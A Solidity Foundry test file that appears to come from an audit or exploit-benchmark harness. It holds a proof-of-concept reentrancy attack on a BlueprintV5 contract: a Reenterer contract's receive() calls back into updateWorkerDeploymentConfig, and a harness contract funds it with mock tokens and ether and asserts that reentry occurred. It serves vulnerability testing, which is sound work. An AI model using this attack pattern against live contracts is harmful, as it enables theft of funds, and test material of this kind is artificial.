// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../src/BlueprintV5.sol";

contract Reenterer_9114_L06_r2 {
    BlueprintV5 public bp;
    address public token;
    bytes32 public projectId;
    bytes32 public requestID;
    uint256 public depth;
    bool public reentered;

    constructor(BlueprintV5 _bp, address _token) {
        bp = _bp;
        token = _token;
    }

    function setup(bytes32 _pid, string memory base64Proposal, address privateWorker, string memory serverURL) external {
        projectId = _pid;
        requestID = bp.createAgentWithToken(_pid, base64Proposal, privateWorker, serverURL, token);
    }

    receive() external payable {
        if (depth < 3) {
            depth++;
            reentered = true;
            bp.updateWorkerDeploymentConfig(token, projectId, requestID, "reentrant-config");
        }
    }

    function attack() external payable {
        bp.updateWorkerDeploymentConfig(token, projectId, requestID, "config");
    }
}

contract Exploit_9114_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        Reenterer_9114_L06_r2 attacker = new Reenterer_9114_L06_r2(blueprint, address(mockToken));
        _attacker(address(attacker));

        mockToken.mint(address(attacker), 1000e18);
        vm.prank(address(attacker));
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("attack-project");
        attacker.setup(pid, "base64Proposal", address(0), "serverURL");
        bytes32 rid = attacker.requestID();

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, rid);

        vm.deal(address(attacker), 10 ether);
        vm.prank(address(attacker));
        attacker.attack{value: 2 ether}();

        assertTrue(attacker.reentered(), "no reentrancy: no ETH refund path exists");
    }
}

